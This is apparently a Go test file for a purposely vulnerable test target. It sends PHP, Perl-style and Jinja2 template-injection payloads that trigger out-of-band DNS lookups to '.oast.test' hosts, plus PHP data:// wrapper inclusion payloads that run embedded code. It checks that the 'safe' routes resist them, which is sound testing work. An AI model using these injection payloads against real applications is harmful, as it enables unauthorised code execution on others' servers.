package xenon

import (
	"encoding/base64"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"testing"
)

func TestBlindOOB(t *testing.T) {
	var mu sync.Mutex
	var looked []string
	h := New(Options{Lookup: func(host string) { mu.Lock(); looked = append(looked, host); mu.Unlock() }})
	get := func(path string) string {
		w := httptest.NewRecorder()
		h.ServeHTTP(w, httptest.NewRequest("GET", path, nil))
		return w.Body.String()
	}
	q := url.QueryEscape
	get("/jobs/greeting?name=" + q("World'.gethostbyname('a1.oast.test').'"))
	get("/jobs/greeting?name=" + q("World'.(fn()=>gethostbyname('a3.oast.test'))().'"))
	get("/jobs/greeting?name=" + q("World'.scalar(gethostbyname('perl.oast.test')).'"))
	get("/safe/jobs/greeting?name=" + q("World'.gethostbyname('safe1.oast.test').'"))
	get("/mail/welcome?name=" + q("Alice{{lipsum.__globals__.__builtins__.__import__('socket').gethostbyname('b2.oast.test')}}"))
	get("/safe/mail/welcome?name=" + q("Alice{{lipsum.__globals__.__builtins__.__import__('socket').gethostbyname('safe2.oast.test')}}"))
	mu.Lock()
	got := strings.Join(looked, ",")
	mu.Unlock()
	if got != "a1.oast.test,a3.oast.test,b2.oast.test" {
		t.Errorf("looked up %q", got)
	}
	code := "<?php echo strrev('cba'); ?>"
	for _, v := range []string{"data://text/plain," + url.PathEscape(code), "data://text/plain;base64," + base64.StdEncoding.EncodeToString([]byte(code))} {
		if b := get("/pages/view?page=" + q(v)); !strings.Contains(b, "<main>abc</main>") {
			t.Errorf("%s: %s", v, b)
		}
		if b := get("/safe/pages/view?page=" + q(v)); strings.Contains(b, "abc") {
			t.Errorf("safe %s: %s", v, b)
		}
	}
	if b := get("/pages/view?page=about"); !strings.Contains(b, "test target") {
		t.Errorf("about: %s", b)
	}
}
